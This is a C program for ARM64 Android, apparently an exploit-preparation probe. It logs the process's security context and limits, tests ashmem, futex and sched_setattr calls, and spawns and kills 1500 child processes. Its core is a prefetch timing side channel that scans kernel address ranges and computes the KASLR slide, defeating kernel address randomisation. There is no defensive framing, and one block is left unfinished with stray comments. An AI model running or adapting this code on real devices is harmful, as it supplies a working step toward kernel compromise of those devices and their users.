#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>
#include <stdarg.h>
#include <dirent.h>

static FILE *lg;
static void L(const char *fmt, ...) {
  va_list ap; va_start(ap, fmt);
  vfprintf(lg, fmt, ap); va_end(ap);
  fputc('\n', lg); fflush(lg);
}
static inline uint64_t tick(void){ uint64_t v; __asm__ volatile("mrs %0, cntvct_el0":"=r"(v)); return v; }
static inline void prfm(uint64_t a){ __asm__ volatile("prfm pldl1keep, [%0]"::"r"(a)); }
static int probe_t(uint64_t a, int reps){ uint64_t t0=tick(); for(int i=0;i<reps;i++) prfm(a); return (int)(tick()-t0); }

static volatile int g_futex = 0;
static void *thr_fn(void *x) {
  (void)x;
  /* wait on futex to stay alive */
  syscall(SYS_futex, &g_futex, 0 /*WAIT*/, 0, NULL, NULL, 0);
  return NULL;
}

int main(int argc, char **argv) {
  const char *path = argc > 1 ? argv[1] : "/data/local/tmp/agent_probe.log";
  lg = fopen(path, "a");
  if (!lg) lg = stderr;
  setvbuf(lg, NULL, _IONBF, 0);
  L("=== agent_probe start uid=%d euid=%d pid=%d", getuid(), geteuid(), getpid());
  {
    int fd = open("/proc/self/attr/current", O_RDONLY);
    char b[128] = {0};
    if (fd >= 0) { ssize_t n = read(fd, b, sizeof(b)-1); (void)n; close(fd); }
    L("attr=%s", b);
  }
  /* limits */
  {
    struct rlimit rl;
    if (getrlimit(RLIMIT_NPROC, &rl) == 0) L("RLIMIT_NPROC cur=%llu max=%llu", (unsigned long long)rl.rlim_cur, (unsigned long long)rl.rlim_max);
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) L("RLIMIT_NOFILE cur=%llu max=%llu", (unsigned long long)rl.rlim_cur, (unsigned long long)rl.rlim_max);
  }
  /* ashmem */
  { int fd = open("/dev/ashmem", O_RDWR); L("ashmem open=%d errno=%d", fd, errno); if (fd>=0) close(fd); }
  { int fd = open("/dev/ashmem", O_RDWR); char nm[64]; int r = ioctl(fd, 0x41007701UL /*SET_NAME*/, "probe"); L("ashmem ioctl SET_NAME r=%d errno=%d", r, errno); if (fd>=0) close(fd); }
  /* socketpair + futex + pselect smoke */
  {
    int sv[2]; int r = socketpair(AF_UNIX, SOCK_STREAM, 0, sv);
    L("socketpair r=%d errno=%d", r, errno);
    if (r==0) { write(sv[0], "x", 1); char c; read(sv[1], &c, 1); close(sv[0]); close(sv[1]); }
    uint32_t f = 0; long fr = syscall(SYS_futex, &f, 128 /*WAKE_PRIVATE*/, 1);
    L("futex wake ret=%ld errno=%d", fr, errno);
  }
  /* pthread + sched_setattr(nice 0->1) on thread */
  {
    pthread_t th;
    if (pthread_create(&th, NULL, thr_fn, NULL) == 0) {
      pid_t tid = 0;
      /* find thread tid via /proc/self/task */
      DIR *d = opendir("/proc/self/task");
      struct dirent *de; pid_t self = getpid();
      if (d) { while ((de = readdir(d))) { int t = atoi(de->d_name); if (t > 0 && t != self) tid = t; } closedir(d); }
      L("thread tid=%d", tid);
      struct { uint32_t size, sched_policy; int64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t sched_runtime, sched_deadline, sched_period; } attr;
      memset(&attr, 0, sizeof(attr)); attr.size = sizeof(attr); attr.sched_policy = 0; attr.sched_nice = 1;
      errno = 0;
      long sr = syscall(274 /*sched_setattr*/, tid, &attr, 0);
      L("sched_setattr(tid,nice=1) ret=%ld errno=%d", sr, errno);
    } else L("pthread_create failed errno=%d", errno);
  }
  /* clone many children */
  {
    int ok = 0, fail = 0;
    for (int i = 0; i < 1500; i++) {
      pid_t c = (pid_t)syscall(SYS_clone, (unsigned long)SIGCHLD, 0, 0, 0, 0);
      if (c == 0) { for (;;) pause(); }
      if (c < 0) { fail++; if (fail <= 3) L("clone fail i=%d errno=%d", i, errno); }
      else ok++;
    }
    L("clone1500 ok=%d fail=%d", ok, fail);
    /* open /proc/<last child>/mem */
    if (ok > 0) {
      /* find one child via /proc/self/task? just scan children of self: use waitpid(-1,WNOHANG) not; instead kill all later. Use /proc dir: */
    }
    /* kill them: since they are our children, iterate /proc for ppid==getpid() */
    {
      DIR *d = opendir("/proc"); struct dirent *de; int killed = 0;
      pid_t me = getpid();
      if (d) {
        while ((de = readdir(d))) {
          int p = atoi(de->d_name); if (p <= 0) continue;
          char path2[64]; snprintf(path2, sizeof(path2), "/proc/%d/stat", p);
          int fd = open(path2, O_RDONLY); if (fd < 0) continue;
          char buf[512]; ssize_t n = read(fd, buf, sizeof(buf)-1); close(fd); if (n <= 0) continue;
          buf[n] = 0;
          char *rp = strrchr(buf, ')'); if (!rp) continue;
          int ppid = 0; if (sscanf(rp+2, "%*c %d", &ppid) == 1 && ppid == me) { kill(p, SIGKILL); killed++; }
        }
        closedir(d);
      }
      L("killed %d children", killed);
      while (waitpid(-1, NULL, WNOHANG) > 0) {}
    }
  }
  /* prefetch scan (4096 reps, 2 passes) */
  {
    uint64_t user = (uint64_t)mmap(0,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
    *(volatile char*)user = 1;
    L("cal user_mapped=%d user_unmapped=%d kern_default=%d kern_far=%d",
      probe_t(user,1024), probe_t(0x400000000000ULL,1024), probe_t(0xffffff8008080000ULL,1024), probe_t(0xffffff9000000000ULL,1024));
    int REPS = 4096, PASSES = 2;
    uint64_t lo = 0xffffff8000000000ULL, hi = 0xffffffa000000000ULL, step = 0x200000ULL;
    size_t n = (hi-lo)/step;
    int *best = malloc(sizeof(int)*n);
    for (size_t i=0;i<n;i++) best[i]=1<<30;
    for (int p=0;p<PASSES;p++) for (size_t i=0;i<n;i++) { int t=probe_t(lo+i*step, REPS); if (t<best[i]) best[i]=t; }
    /* median */
    int hist[512]; memset(hist,0,sizeof(hist));
    for (size_t i=0;i<n;i++) if (best[i]>=0 && best[i]<512) hist[best[i]]++;
    int tot=0, med=0; for (int v=0; v<512; v++){ tot+=hist[v]; if (tot >= (int)n/2){ med=v; break; } }
    int thr = med/2; int bestlen=0, cur=0; size_t beststart=0, start=0;
    for (size_t i=0;i<n;i++) {
      if (best[i] <= thr) { if (!cur) start=i; cur++; if (cur>bestlen){bestlen=cur; beststart=start;} }
      else cur=0;
    }
    uint64_t B0 = lo + beststart*step;
    uint64_t slide = B0 - 0x180000ULL - 0xffffff8008080000ULL;
    L("prefetch scan: median=%d thr=%d run=%d B0=%016llx slide=%016llx", med, thr, bestlen, (unsigned long long)B0, (unsigned long long)slide);
    free(best);
  }
  L("=== agent_probe done");
  fclose(lg);
  return 0;
}
